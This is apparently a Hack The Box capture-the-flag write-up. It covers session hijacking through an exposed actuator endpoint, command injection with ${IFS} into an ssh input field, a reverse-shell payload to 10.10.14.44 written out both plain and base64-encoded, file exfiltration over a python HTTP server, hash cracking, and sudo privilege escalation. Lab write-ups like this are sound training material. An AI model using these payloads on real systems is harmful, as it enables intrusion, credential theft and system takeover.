Nmap Scan: We can see that 2 services are running which are HTTP and SSH
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/e4ec5aa4-51ba-4247-8154-6fc554ec3ee1)

Upon inspecting we are presented with this website
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/9e278c3d-b0aa-4a48-8128-225278d932bb)

Then we enumerate the url to indentify the directories and found some interesting dirs
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/dad99009-17ee-46ba-9573-6a6eaab57bba)

when we view the /actuator/sessions, it looks like some cookies of the users are presented and we can try to use the cookies via burp
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/3edf60db-cd05-46ee-ae8c-7eac3c568315)


we can change the cookie value to the one we got above upon trying to reach the admin page
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/c68853f1-07eb-4aa6-867d-aedfdc278775)

----------------------------------------------------------------------------------------------------------------------------------------

Next part is code injection by using this input field, it uses the ssh command: ssh username@host.
We can try to bypass the command by inserting ; before and ;# after the username to bypass the ssh command and insert our command in between it. We also need ${IFS} to represent our whitespace as a normal space is not permissible in the input field.
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/c6b9669d-f474-44cc-bf95-5dabe9a56194)


So, our payload will look like this if we wanted to spawn a reverse shell

`sh -i >& /dev/tcp/10.10.14.44/7879 0>&1`

However, there is an '&' and it cannot be included in the payload, so we encode it in base64 and decode it afterwards and run it with bash:

`echo${IFS}c2ggLWkgPiYgL2Rldi90Y3AvMTAuMTAuMTQuNDQvNzg3OSAwPiYxCg==|base64${IFS}-d|bash`
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/b05ac9b4-1792-4f7a-8016-afaa2075f155)


and we setup a listener on our machine and got a reverse shell set up!
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/4e234aab-26b7-4639-bc42-9603856ada20)


There is an interesting file here and we need to analyze it on our machine. So we need to transfer the file via a http server on the target machine. Using the same method as above, we use this payload on the username field to setup a http server for our file transfer: 

`python3${IFS}-m${IFS}http.server${IFS}6688`

Then we can retrieve the file by accessing the server on port 6688
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/5ed72385-1028-41a3-a12c-0ae9b1080e37)


in the jar archive, it contains this file which has the credential for a postgresql server
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/628eb13d-6406-4917-9fe8-1fbc9c9d10a1)


now got the hashed password for a user and its not admin, we found josh based on /etc/passwd. we will use john to find the plaintext password
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/cbc365f7-e920-4def-9a66-88e29049845f)


Then we ssh into the target with the obtained credentials as josh and we got the flag
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/35de18fc-3964-4ca5-bf21-349c28a0d2b4)

----------------------------------------------------------------------------------------------------------------------------------------

Next is privilege escalation, by checking sudo -l, we can run ssh as sudo. So we used GTFObins and check for sudo command to escalate our priv.
![image](https://github.com/J4deH/Hack-The-Box/assets/73154641/b168a274-e0f4-4fed-be32-1f087adce4e3)


and we are doneee!
